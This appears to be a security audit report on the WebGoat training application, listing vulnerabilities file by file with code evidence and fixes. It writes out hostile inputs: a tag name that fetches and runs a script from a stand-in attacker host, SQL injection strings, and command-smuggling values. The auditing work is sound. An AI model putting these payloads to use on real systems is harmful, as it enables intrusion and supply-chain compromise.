
## .github/workflows/build.yml

### [MEDIUM] Third-party GitHub Actions pinned to mutable tags (supply-chain risk)
- **File**: `.github/workflows/build.yml:19-31`
- **CWE**: CWE-494
- **Evidence**:
```yaml
-   name: Checkout git repository
    uses: actions/checkout@v7
-   name: Setup python
    uses: actions/setup-python@v7
...
-   name: Pre-commit checks
    uses: pre-commit/action@v3.0.1
-   name: pre-commit-c-lite
    uses: pre-commit-ci/lite-action@v1.2.0
```
- **Explanation**: All external actions are referenced by mutable tags (`v7`, `v3.0.1`, `v1.2.0`) rather than full commit SHAs. If any of these repositories (especially third-party ones like `pre-commit/action` or `pre-commit-ci/lite-action`) is compromised or a tag is force-moved, malicious code will automatically execute in this workflow with access to the job's `GITHUB_TOKEN` and runner environment. Pinning actions to immutable commit SHAs (and reviewing updates) eliminates this vector.

### [LOW] No explicit `permissions` restriction on the workflow's GITHUB_TOKEN
- **File**: `.github/workflows/build.yml:1-12`
- **CWE**: CWE-250
- **Evidence**:
```yaml
name: "Main / Pull requests build"
on:
    pull_request:
        ...
    push:
        branches:
            - main
```
- **Explanation**: The workflow declares no top-level or job-level `permissions:` block, so the `GITHUB_TOKEN` is provisioned with the repository's default permissions, which for many repositories still includes write access to contents/packages. On `push` to `main` and on same-repository pull requests, any compromise of a build step (e.g., via a malicious Maven plugin pulled during `mvn verify`, or a compromised action) could abuse the over-privileged token to modify the repository or publish artifacts. Adding a minimal `permissions: contents: read` block enforces least privilege.

## .github/workflows/release.yml

### [HIGH] Shell command injection via `github.ref_name` in workflow `run` steps
- **File**: `.github/workflows/release.yml:25`
- **CWE**: CWE-78
- **Evidence**:
```
echo "WEBGOAT_TAG_VERSION=${{ github.ref_name }}" >> $GITHUB_ENV
WEBGOAT_MAVEN_VERSION=${{ github.ref_name }}
echo "WEBGOAT_MAVEN_VERSION=${WEBGOAT_MAVEN_VERSION:1}" >> $GITHUB_ENV
```
- **Explanation**: `${{ github.ref_name }}` is a GitHub expression that is textually interpolated into the bash script *before* execution, so a malicious tag name becomes executable shell code. The workflow triggers on any push of a tag matching `v*`, and any user with write access to the repository can push such a tag (no environment protection can gate the trigger itself, since the injection happens in the first steps). Git refnames permit `$`, `(`, `)`, `` ` ``, `;`, `&`, `|`, so a tag such as `v$(curl -s https://evil.example/p.sh|sh)` (or using backticks/`;`) injects arbitrary commands. The injected code runs in a job granted `contents: write` and with access to `secrets.DOCKERHUB_TOKEN` (lines 57–58) and the `GITHUB_TOKEN` (line 44). An attacker can exfiltrate the Docker Hub token and push backdoored `webgoat/webgoat:latest` images to every user, or use the `GITHUB_TOKEN` to tamper with repository content — a write-to-admin/supply-chain privilege escalation. The same tainted value is re-interpolated into the shell at line 30 (`-DnewVersion=${{ env.WEBGOAT_MAVEN_VERSION }}`), extending the injection surface. The fix is to pass the value through the `env:` mapping (`env: REF_NAME: ${{ github.ref_name }}`) and reference `$REF_NAME` in the script instead of using `${{ }}` interpolation.

### [MEDIUM] Third-party GitHub Actions pinned to mutable tags with elevated token access (supply chain risk)
- **File**: `.github/workflows/release.yml:113`
- **CWE**: CWE-1357
- **Evidence**:
```
      - uses: softprops/action-gh-release@v3
...
      - uses: devops-infra/action-commit-push@v1.5.0
        with:
            github_token: "${{ secrets.GITHUB_TOKEN }}"
...
      - uses: devops-infra/action-pull-request@v1.4.0
        with:
            github_token: "${{ secrets.GITHUB_TOKEN }}"
```
- **Explanation**: The workflow depends on third-party actions (`softprops/action-gh-release`, `devops-infra/action-commit-push`, `devops-infra/action-pull-request`) referenced by mutable version tags rather than full-length commit SHAs. If any of these upstream repositories (in particular the personal `devops-infra` account, which is outside a vendor organization) is compromised or a tag is force-moved, the attacker's code executes in this workflow with `contents: write` and `pull-requests: write` permissions and a `GITHUB_TOKEN` explicitly passed to it, allowing release artifact tampering, malicious commits to `main`, or secret/token exfiltration. This is a concrete CI/CD supply chain weakness; GitHub's security hardening guidance requires pinning third-party actions to a full commit SHA.

## Dockerfile

_No vulnerabilities found._

## pom.xml

### [HIGH] Vulnerable dependency: XStream 1.4.5 (multiple deserialization RCE CVEs)
- **File**: `pom.xml:112` (declared at `pom.xml:146-149` and `pom.xml:333-336`)
- **CWE**: CWE-1104
- **Evidence**:
```
<xstream.version>1.4.5</xstream.version>
...
<dependency>
  <groupId>com.thoughtworks.xstream</groupId>
  <artifactId>xstream</artifactId>
  <version>${xstream.version}</version>
</dependency>
```
- **Explanation**: XStream 1.4.5 is affected by numerous critical vulnerabilities (e.g. CVE-2021-21344, CVE-2021-21345, CVE-2020-26258, CVE-2020-26259 — RCE/SSRF/file-write via crafted XML), all fixed in 1.4.18. Because it is a compile-scope runtime dependency of the application, any endpoint that unmarshals attacker-controlled XML with a default (unhardened) XStream instance is exploitable to remote code execution. Even where the usage is an intentional lesson, the library is packaged into the shipped artifact, so any other code path touching it inherits the vulnerable gadget surface.

### [MEDIUM] Vulnerable dependency pinned: commons-collections 3.2.1 (InvokerTransformer deserialization gadget)
- **File**: `pom.xml:71`
- **CWE**: CWE-1104
- **Evidence**:
```
<!-- do not update necessary for lesson -->
<commons-collections.version>3.2.1</commons-collections.version>
```
- **Explanation**: The parent POM pins commons-collections 3.2.1 for the whole reactor build (the comment confirms it is deliberately kept outdated and consumed by submodules). Commons-collections 3.2.1 is the classic Java deserialization gadget chain (CVE-2015-6420 / ysoserial `CommonsCollections*` chains). Any endpoint in the application that deserializes attacker-supplied Java objects with this library on the classpath is exploitable to unauthenticated remote code execution. The version should be upgraded or the gadget classes excluded where the lesson permits.

### [LOW] Software composition analysis (OWASP dependency-check) only runs in an opt-in profile
- **File**: `pom.xml:832-861`
- **CWE**: CWE-1104
- **Evidence**:
```
<profile>
  <id>owasp</id>
  <activation>
    <activeByDefault>false</activeByDefault>
  </activation>
  ...
  <dependency-check-maven>
    ...
    <failBuildOnCVSS>7</failBuildOnCVSS>
```
- **Explanation**: The dependency-check SCA gate (`failBuildOnCVSS=7`) is disabled by default (`activeByDefault=false`), so routine `mvn install`/CI builds ship vulnerable libraries (as demonstrated by the XStream 1.4.5 pin above) without any failing check. The only related default control is the enforcer rule at `pom.xml:660-676`, which bans solely `log4j-core`. Vulnerable-dependency detection should run on every build rather than requiring an explicit `-Powasp`.

_No other vulnerabilities found in this file._

## src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java

### [HIGH] Insecure deserialization executing attacker-controlled commands (gadget in `readObject`)
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:46-67`
- **CWE**: CWE-502
- **Evidence**:
```
private void readObject(ObjectInputStream stream) throws Exception {
  // unserialize data so taskName and taskAction are available
  stream.defaultReadObject();
  ...
  if ((taskAction.startsWith("sleep") || taskAction.startsWith("ping"))
      && taskAction.length() < 22) {
    log.info("about to execute: {}", taskAction);
    try {
      Process p = Runtime.getRuntime().exec(taskAction);
```
- **Explanation**: This class performs dangerous work inside `readObject()`: any code that deserializes a `VulnerableTaskHolder` stream supplied by an attacker (e.g., an endpoint accepting serialized Java objects, a session store, or any other deserialization sink where this class is on the classpath) causes a command to be executed via `Runtime.getRuntime().exec(taskAction)` during deserialization itself — no further invocation of the object is needed. The attacker fully controls `taskAction` by crafting the serialized object, so any string beginning with `sleep` or `ping` under 22 characters is run as an OS command (e.g., `ping localhost&cmd`, `sleep 5&cmd` style payloads within the length limit, or simply `sleep`/`ping` variants to prove execution and cause denial of service). The timestamp check is trivially bypassed by setting `requestedExecutionTime` to `LocalDateTime.now()` at serialization time. The length/`startsWith` guard restricts but does not eliminate exploitation; the root cause is executing logic on deserialized, untrusted data in `readObject`, which should only restore fields.

## src/main/java/org/owasp/webgoat/container/MvcConfiguration.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java

### [HIGH] Passwords stored and compared in plaintext using NoOpPasswordEncoder
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:96-99`
- **CWE**: CWE-261 (Improper Handling of Insufficient Encoding or Encoding Errors) / CWE-916 (Use of Password Hash With Insufficient Computational Effort)
- **Evidence**:
```java
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: `NoOpPasswordEncoder` performs no hashing whatsoever — passwords are stored and compared as raw plaintext. Any read access to the user store (database dump, backup, SQL injection elsewhere, log leakage) immediately compromises every user credential, and the same plaintext passwords likely reused elsewhere by users are exposed. Spring Security explicitly marks this encoder as deprecated for production use; a `BCryptPasswordEncoder` (or similar adaptive hash) should be used instead.

### [HIGH] CSRF protection globally disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:71`
- **CWE**: CWE-352 (Cross-Site Request Forgery)
- **Evidence**:
```java
.csrf(csrf -> csrf.disable())
```
- **Explanation**: With CSRF protection disabled for the entire application, any state-changing request (lesson submissions, profile changes, admin actions under `/service/admin/**`, etc.) can be forged by a malicious third-party page that the authenticated victim visits. Since authentication relies on the `JSESSIONID` cookie sent automatically by the browser, an attacker can perform actions as the logged-in user without their knowledge. Session-cookie-based form login without CSRF tokens is directly exploitable.

### [MEDIUM] All security response headers disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:72`
- **CWE**: CWE-693 (Protection Mechanism Failure)
- **Evidence**:
```java
.headers(headers -> headers.disable())
```
- **Explanation**: Disabling the headers configuration removes Spring Security's defaults: `X-Content-Type-Options: nosniff`, `X-XSS-Protection`, cache-control, HSTS, and — critically — no `Content-Security-Policy` or `X-Frame-Options` is emitted anywhere. This makes the application significantly more susceptible to exploitation of any XSS bugs (which WebGoat-style lesson code commonly contains) by removing CSP as a mitigating layer, enables clickjacking via framing, and allows MIME-sniffing attacks.

### [MEDIUM] Actuator endpoints exposed without authentication
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:45-46`
- **CWE**: CWE-16 (Configuration) / CWE-284 (Improper Access Control)
- **Evidence**:
```java
"/actuator/**")
    .permitAll()
```
- **Explanation**: The entire `/actuator/**` path is permitted to unauthenticated users. Depending on which actuator endpoints are enabled, this can leak sensitive information (`/actuator/env` — environment variables and properties including potential secrets, `/actuator/configprops`, `/actuator/heapdump` — memory dump containing session tokens/credentials) and, if `/actuator/env` POST or `/actuator/restart` are enabled, allow runtime configuration manipulation. Broad wildcard exposure of actuator endpoints to anonymous users is a well-known critical misconfiguration; access should be restricted to authenticated admin roles at minimum.

## src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java

### [HIGH] Missing function-level authorization allows any user to delete all users' mail
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:67-71`
- **CWE**: CWE-862 (Missing Authorization)
- **Evidence**:
```java
@DeleteMapping("/mail")
@ResponseStatus(HttpStatus.ACCEPTED)
public void deleteAllMail() {
  mailboxRepository.deleteAll();
}
```
- **Explanation**: The delete endpoint takes no `Authentication` parameter and performs no ownership or role check — it calls `mailboxRepository.deleteAll()`, wiping the mailboxes of **every** user in the system. Any authenticated user (or anonymous caller, if the security config permits, which the `anonymous` fallbacks elsewhere in this controller suggest is a real possibility) can issue a single `DELETE /mail` request and destroy all other users' mailbox data. This is a broken-access-control flaw: the operation should be scoped to the caller's own mailbox (`deleteByRecipient(username)`) and restricted to authorized roles.

### [MEDIUM] Unauthenticated/unauthorized email injection: arbitrary recipient and spoofed sender
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:58-65`
- **CWE**: CWE-862 (Missing Authorization) / CWE-917-ish spoofing via user-controlled fields
- **Evidence**:
```java
@PostMapping("/mail")
@ResponseStatus(HttpStatus.CREATED)
public void sendEmail(@RequestBody Email email) {
  // time is @JsonIgnore (server-controlled). Stamp the receipt time here: Spring Boot 4 / Jackson
  // 3 deserializes via the all-args constructor, which bypasses the field's default initializer.
  email.setTime(LocalDateTime.now());
  mailboxRepository.save(email);
}
```
- **Explanation**: The endpoint binds the entire client-supplied `Email` object and persists it without any validation or authorization. The caller fully controls the `recipient` and `sender` fields, so any user can: (1) plant emails in **another user's** mailbox (e.g., a phishing message that appears to come from the system or an administrator — the mailbox is used by security lessons, so a spoofed "password reset" style email can directly manipulate victims), and (2) spoof the sender identity since no server-side sender attribution occurs. There is also no rate limiting or CSRF consideration documented for this state-changing POST. The server should derive the sender from the authenticated principal and restrict recipients per lesson/authorization rules.

### [LOW] Anonymous fallback masks unauthenticated access instead of failing closed
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:36`
- **CWE**: CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```java
String username = (null != authentication) ? authentication.getName() : "anonymous";
```
- **Explanation**: Rather than relying on the security filter chain to guarantee an authenticated principal, the controller silently degrades to the pseudo-user `"anonymous"` when `Authentication` is null. If the `/mail` endpoints are ever reachable without authentication (misconfigured security rules, permitAll on error/static paths, etc.), the anonymous mailbox becomes a shared, readable/writable store for unauthenticated visitors instead of the request being rejected. The controller should fail closed (require authentication) rather than substituting a default identity.

## src/main/java/org/owasp/webgoat/container/users/UserService.java

### [HIGH] SQL injection in dynamic `CREATE SCHEMA` statement
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:78`
- **CWE**: CWE-89
- **Evidence**:
```java
jdbcTemplate.execute("CREATE SCHEMA \"" + webGoatUser.getUsername() + "\" authorization dba");
```
- **Explanation**: The username is concatenated directly into a DDL statement executed via `JdbcTemplate`. Since `addUser()` accepts an arbitrary, user-supplied username (only checked for prior existence, not for format), an attacker can register a username containing double quotes and SQL syntax (e.g. `x" authorization dba; <attacker SQL>;--`). The injected SQL runs with the privileges of the application's DB user (the schema is created `authorization dba`), allowing the attacker to manipulate or read arbitrary database objects, including other users' credentials and progress data. The username should be validated against a strict allowlist (e.g. `[a-zA-Z0-9_-]+`) or handled via a safe identifier-quoting mechanism before being used in DDL.

### [HIGH] Passwords stored and reset in plain text (NoOpPasswordEncoder)
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:99`
- **CWE**: CWE-256
- **Evidence**:
```java
   * @param newPassword the new (plain-text) password – stored as-is because WebGoat uses
   *     {@link org.springframework.security.crypto.password.NoOpPasswordEncoder}
...
    userRepository.save(new WebGoatUser(username, newPassword, existing.getRole()));
```
- **Explanation**: The Javadoc explicitly states passwords are persisted as-is because the application uses `NoOpPasswordEncoder`. Both at registration (`addUser`, line 47) and on password reset (line 99), the raw password is written to the database. Anyone who obtains a read of the user table (e.g. via the SQL injection above, a backup leak, or log/debug exposure) recovers every user's cleartext password, which typically grants access to other systems where users reuse credentials. Passwords must be hashed with an adaptive salted hash (BCrypt/Argon2/PBKDF2) and the encoder must not be `NoOpPasswordEncoder`.

## src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java

### [HIGH] Security question verification bypass via missing-key logic flaw
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:57-79`
- **CWE**: CWE-287
- **Evidence**:
```java
public boolean verifyAccount(Integer userId, HashMap<String, String> submittedQuestions) {
  // short circuit if no questions are submitted
  if (submittedQuestions.entrySet().size() != secQuestionStore.get(verifyUserId).size()) {
    return false;
  }

  if (submittedQuestions.containsKey("secQuestion0")
      && !submittedQuestions
          .get("secQuestion0")
          .equals(secQuestionStore.get(verifyUserId).get("secQuestion0"))) {
    return false;
  }

  if (submittedQuestions.containsKey("secQuestion1")
      && !submittedQuestions
          .get("secQuestion1")
          .equals(secQuestionStore.get(verifyUserId).get("secQuestion1"))) {
    return false;
  }

  // else
  return true;
}
```
- **Explanation**: The answer checks are guarded by `containsKey(...)`, so the verification only fails when the expected key is *present with a wrong value*. An attacker who knows the victim's `userId` simply submits a map of size 2 containing two arbitrary parameter names (e.g. `secQuestion2=anything&secQuestion3=anything` or any other keys). The size check passes (2 == 2), both `containsKey` conditions evaluate to `false`, and the method returns `true` — the account-recovery/security-question challenge is fully bypassed without knowing any answer. This is a classic broken-authentication logic flaw (the lesson this code comes from is literally named "auth bypass"). Additionally, the `userId` parameter is never used to look up per-user questions, so verification for *any* account is validated against the single hardcoded `verifyUserId` store, meaning a successful bypass (or even a correct guess against the static answers) authenticates any user. Impact: full account takeover via the password-reset flow. The fix is to require the presence of the expected keys and reject any unexpected parameters, and to look up the questions by the supplied `userId`.

## src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java

### [HIGH] SQL Injection in password parameter allowing authentication bypass
- **File**: `src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java:43-49`
- **CWE**: CWE-89
- **Evidence**:
```java
PreparedStatement statement =
    connection.prepareStatement(
        "select password from challenge_users where userid = '"
            + username_login
            + "' and password = '"
            + password_login
            + "'");
ResultSet resultSet = statement.executeQuery();
```
- **Explanation**: Although a `PreparedStatement` object is created, the SQL query is built by concatenating user-controlled input directly into the SQL string, so the prepared statement provides no parameterization. The `username_login` parameter is constrained to the literal value `Larry` by the check on line 39, but `password_login` is fully attacker-controlled. An attacker submits `username_login=Larry` and `password_login=' OR '1'='1` (or `x' OR '1'='1' --`), producing:

  `select password from challenge_users where userid = 'Larry' and password = '' OR '1'='1'`

  The `OR '1'='1'` condition makes the WHERE clause true for every row, so `resultSet.next()` succeeds and the flag is returned without knowing Larry's password. This is an authentication bypass via SQL injection. Depending on the database, further injection (e.g., stacked queries or UNION-based extraction of other tables' data through error/boolean channels) may also be possible. The fix is to use a true parameterized query with `?` placeholders and `statement.setString(...)`.

## src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java

### [HIGH] Use of broken hash algorithm MD5 with unsalted weak secrets
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:39-42`
- **CWE**: CWE-327 (also CWE-759 – use of one-way hash without salt)
- **Evidence**:
```java
    String secret = SECRETS[new Random().nextInt(SECRETS.length)];

    MessageDigest md = MessageDigest.getInstance("MD5");
    md.update(secret.getBytes());
    byte[] digest = md.digest();
    md5Hash = DatatypeConverter.printHexBinary(digest).toUpperCase();
```
- **Explanation**: The endpoint computes an unsalted MD5 digest of a secret value and returns it to the client. MD5 is cryptographically broken and unsalted MD5 of a password is trivially reversible: an attacker who receives the hash can look it up in a precomputed rainbow table or brute-force it in milliseconds, recovering the original secret. If this pattern (hash-then-compare against user-supplied values, as in `completed()` at line 74) were used for real credential verification, any leak of the hash would directly compromise the credential. Even in this challenge context, the hash is fully invertible, defeating the intended protection. Use a salted, slow password hash (Argon2/bcrypt/PBKDF2) or a random high-entropy challenge instead of MD5 over a dictionary word.

### [MEDIUM] Hardcoded weak secret values used as credentials
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:28`
- **CWE**: CWE-798 (use of hard-coded credentials) / CWE-521 (weak password requirements)
- **Evidence**:
```java
  public static final String[] SECRETS = {"secret", "admin", "password", "123456", "passw0rd"};
```
- **Explanation**: The "secrets" whose hashes are meant to be protected are a small, hard-coded set of the most common dictionary passwords. Because the candidate set is only 5 values, an attacker does not even need to crack the hash — they can request the hash endpoint, then submit each of the 5 known candidates (or simply all common passwords) to `POST /crypto/hashing` and pass the check by brute force in a handful of requests. Any verification scheme built on this constant set provides no real secrecy.

### [LOW] Insecure random number generator used for secret selection
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:37` (also line 55)
- **CWE**: CWE-330 (use of insufficiently random values)
- **Evidence**:
```java
    String secret = SECRETS[new Random().nextInt(SECRETS.length)];
```
- **Explanation**: `java.util.Random` is not cryptographically secure; its output is predictable from a small number of observed outputs (or a known seed/time). Since the selection here is over a tiny fixed set anyway, the practical impact is limited, but any security decision based on `Random` output is predictable to an attacker. Use `java.security.SecureRandom` for any security-relevant choice.

## src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java

### [MEDIUM] Private key material exposed to the client via HTTP GET endpoint
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java:37-50`
- **CWE**: CWE-321 (Use of Hard-coded Cryptographic Key) / CWE-200 (Exposure of Sensitive Information) — specifically, transmission of private key material out of the trust boundary
- **Evidence**:
```java
@RequestMapping(path = "/crypto/signing/getprivate", produces = MediaType.TEXT_HTML_VALUE)
@ResponseBody
public String getPrivateKey(HttpServletRequest request)
    throws NoSuchAlgorithmException, InvalidAlgorithmParameterException {

  String privateKey = (String) request.getSession().getAttribute("privateKeyString");
  if (privateKey == null) {
    KeyPair keyPair = CryptoUtil.generateKeyPair();
    privateKey = CryptoUtil.getPrivateKeyInPEM(keyPair);
    request.getSession().setAttribute("privateKeyString", privateKey);
    request.getSession().setAttribute("keyPair", keyPair);
  }
  return privateKey;
}
```
- **Explanation**: The server generates an RSA key pair, stores it in the session, and then hands the **private key in PEM form directly to the client** over an endpoint mapped with `@RequestMapping` (i.e., reachable via plain GET, with no method restriction). A fundamental principle of asymmetric cryptography is that the private key must never leave the party that owns it; signing should be performed server-side. By serving the private key, anyone who can read the response — an attacker on the network if TLS is not enforced, a browser extension, XSS payload in the same origin, a proxy that logs response bodies, or a shared/over-the-shoulder session — obtains the full private key. Because the endpoint is a GET, the key material can also end up in caches or be fetched cross-site via simple `<img>`/fetch-style techniques (no CSRF-relevant state change, but the response body is the secret). The correct design is to keep the private key server-side (or never persist it at all) and have the client submit the *message to sign*, returning only the signature. Severity is moderated by the fact that the key is a per-session, lesson-scoped throwaway key rather than a long-lived production key, but the pattern itself is a concrete crypto-design weakness that would be critical if the key guarded anything of value.

Secondary observation (not counted as a separate finding since exploitability depends on unseen code): in `completed()` (line 59-60), `keyPair` is read from the session and dereferenced without a null check; a request to `/crypto/signing/verify` before `/crypto/signing/getprivate` was ever called causes an unhandled `NullPointerException` (500 response), which can be used to spam error noise but is primarily a robustness issue rather than a security vulnerability.

## src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java

### [CRITICAL] Unsafe deserialization of attacker-controlled user input
- **File**: `src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java:42-45`
- **CWE**: CWE-502
- **Evidence**:
```java
try (ObjectInputStream ois =
    new ObjectInputStream(new ByteArrayInputStream(Base64.getDecoder().decode(b64token)))) {
  before = System.currentTimeMillis();
  Object o = ois.readObject();
  if (!(o instanceof VulnerableTaskHolder)) {
```
- **Explanation**: The raw, Base64-decoded `token` request parameter is passed directly into `ObjectInputStream.readObject()` with no allow-listing, look-ahead validation (e.g., `ObjectInputFilter`), or integrity check. Any user who can reach `POST /InsecureDeserialization/task` (the endpoint has no authentication gate shown) can supply an arbitrary serialized object stream. Crucially, the type check `o instanceof VulnerableTaskHolder` happens *after* `readObject()` has already completed, so the entire deserialization — including invocation of `readObject()`/`readResolve()` logic of any gadget class on the application classpath — executes before any validation occurs. This enables classic Java deserialization gadget-chain attacks: remote code execution (e.g., via Commons-Collections-style gadgets if present, or the deliberately vulnerable `VulnerableTaskHolder` which executes a command in its constructor), or denial of service. The subsequent delay-based checks (`delay > 7000` / `delay < 3000`) are only a grading heuristic and provide no security mitigation; they do not prevent the payload from having already executed inside `readObject()`.

## src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java

### [HIGH] Predictable session identifiers generated with `java.util.Random` and sequential counter
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:25-30`
- **CWE**: CWE-330 (Use of Insufficiently Random Values) / CWE-344 (Insecure Session ID Generation)
- **Evidence**:
```java
private static long id = new Random().nextLong() & Long.MAX_VALUE;
...
private static final Supplier<String> GENERATE_SESSION_ID =
    () -> ++id + "-" + Instant.now().toEpochMilli();
```
- **Explanation**: Session IDs are built from a monotonically incrementing counter (`++id`) concatenated with the current epoch millisecond. `java.util.Random` is not cryptographically secure, and even its seed value becomes irrelevant once an attacker observes a single legitimate session ID: every subsequent ID is simply `observed_id + n` plus a guessable timestamp. An attacker who obtains or sniffs one session token can enumerate neighboring IDs (`<id+1>-<timestamp>`) and submit them to `authenticate()`, which authenticates any ID present in the `sessions` queue (line 40-44), resulting in full session hijacking of other users.

### [CRITICAL] Random probabilistic authentication bypass ("auto-login" backdoor)
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:28,55-61`
- **CWE**: CWE-287 (Improper Authentication) / CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```java
private static final DoublePredicate PROBABILITY_DOUBLE_PREDICATE = pr -> pr < 0.75;
...
protected void authorizedUserAutoLogin() {
  if (!PROBABILITY_DOUBLE_PREDICATE.test(ThreadLocalRandom.current().nextDouble())) {
    Authentication authentication = AUTHENTICATION_SUPPLIER.get();
    authentication.setAuthenticated(true);
    addSession(authentication.getId());
  }
}
```
- **Explanation**: For any request that does not carry a valid session ID, `authenticate()` calls `authorizedUserAutoLogin()`, which grants a fully authenticated session with 25% probability (predicate is true 75% of the time, and the branch runs only when it is false). An unauthenticated attacker simply needs to send unauthenticated requests repeatedly; after a handful of attempts (expected ~3-4) one will be randomly marked `authenticated(true)` and registered as a valid session, giving the attacker a legitimate session without any credentials. This is an unconditional, credential-free authentication bypass reachable by brute-force retry.

### [MEDIUM] Race conditions on shared static session state (duplicate/corrupted session IDs)
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:24-25,63-68`
- **CWE**: CWE-362 (Concurrent Execution using Shared Resource with Improper Synchronization)
- **Evidence**:
```java
private Queue<String> sessions = new LinkedList<>();
private static long id = new Random().nextLong() & Long.MAX_VALUE;
...
protected boolean addSession(String sessionId) {
  if (sessions.size() >= MAX_SESSIONS) {
    sessions.remove();
  }
  return sessions.add(sessionId);
}
```
- **Explanation**: The component is `@ApplicationScope` (a singleton shared by all concurrent requests), but the `LinkedList` session queue and the static `id` counter are mutated without any synchronization. Concurrent `authenticate()` calls can interleave in `addSession()` (check-then-act on `size()`/`remove()`), corrupting the queue or throwing `NoSuchElementException`, and the non-atomic `++id` can produce duplicate session IDs. Duplicate IDs mean two different users can be bound to the same session identifier, causing one user to be authenticated as another (session confusion/cross-user access).

## src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java

### [HIGH] Insecure Direct Object Reference — missing authorization on profile modification
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java:40-58`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```java
@PutMapping(path = "/IDOR/profile/{userId}", consumes = "application/json")
@ResponseBody
public AttackResult completed(
    @PathVariable("userId") String userId, @RequestBody UserProfile userSubmittedProfile) {

  String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
  // this is where it starts ... accepting the user submitted ID and assuming it will be the same
  // as the logged in userId and not checking for proper authorization
  ...
  UserProfile currentUserProfile = new UserProfile(userId);
  if (userSubmittedProfile.getUserId() != null
      && !userSubmittedProfile.getUserId().equals(authUserId)) {
    // let's get this started ...
    currentUserProfile.setColor(userSubmittedProfile.getColor());
    currentUserProfile.setRole(userSubmittedProfile.getRole());
    // we will persist in the session object for now in case we want to refer back or use it later
    userSessionData.setValue("idor-updated-other-profile", currentUserProfile);
```
- **Explanation**: The endpoint takes a user-controlled `userId` path variable and a JSON body containing `userId`, `role`, and `color`, then persists the resulting profile for that ID without ever verifying that the authenticated user (`authUserId`) is authorized to modify the target account. An attacker who is authenticated as user A can simply issue `PUT /IDOR/profile/<victimId>` with an arbitrary body (e.g., `{"userId":"<victimId>","role":0,"color":"red"}`) to modify another user's profile, including escalating the victim's `role` field. The `authUserId` value is read from the session but is never used to enforce an ownership check — it is only compared to decide which feedback message to return, so the unauthorized modification succeeds regardless. Impact: horizontal privilege escalation / tampering with other users' data (broken object-level authorization).

*Note: this is an intentionally vulnerable lesson endpoint in WebGoat (OWASP's deliberate training application); in a production codebase this would be a genuine high-severity broken access control flaw requiring a server-side ownership/authorization check before applying the update.*

## src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java

### [HIGH] Insecure Direct Object Reference — horizontal access control missing on profile endpoint
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java:43-59`
- **CWE**: CWE-639
- **Evidence**:
```java
public AttackResult completed(@PathVariable("userId") String userId) {

  Object obj = userSessionData.getValue("idor-authenticated-as");
  if (obj != null && obj.equals("tom")) {
    // going to use session auth to view this one
    String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
    if (userId != null && !userId.equals(authUserId)) {
      // on the right track
      UserProfile requestedProfile = new UserProfile(userId);
      // secure code would ensure there was a horizontal access control check prior to dishing up
      // the requested profile
      if (requestedProfile.getUserId() != null
          && requestedProfile.getUserId().equals("2342388")) {
        return success(this)
            .feedback("idor.view.profile.success")
            .output(requestedProfile.profileToMap().toString())
            .build();
```
- **Explanation**: The `/IDOR/profile/{userId}` endpoint accepts an arbitrary, attacker-controlled `userId` path variable and constructs a `UserProfile` directly from it. The only check performed is that the requested ID differs from the session's own authenticated user ID (`!userId.equals(authUserId)`) — i.e., it actively *requires* requesting another user's identifier. There is no server-side authorization check verifying that the authenticated user is permitted to view the requested profile (the code even comments that this check is missing). Any authenticated user in the "tom" session state can enumerate user IDs (e.g., `GET /IDOR/profile/2342388`) and retrieve another user's profile data, which is returned in the response output. This is a classic broken object-level authorization (IDOR) flaw allowing unauthorized disclosure of other users' personal data. Note: this appears to be an intentionally vulnerable lesson endpoint (WebGoat), but the weakness is real and exploitable as written; a production implementation must enforce an ownership/role check on the requested object before returning it.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java

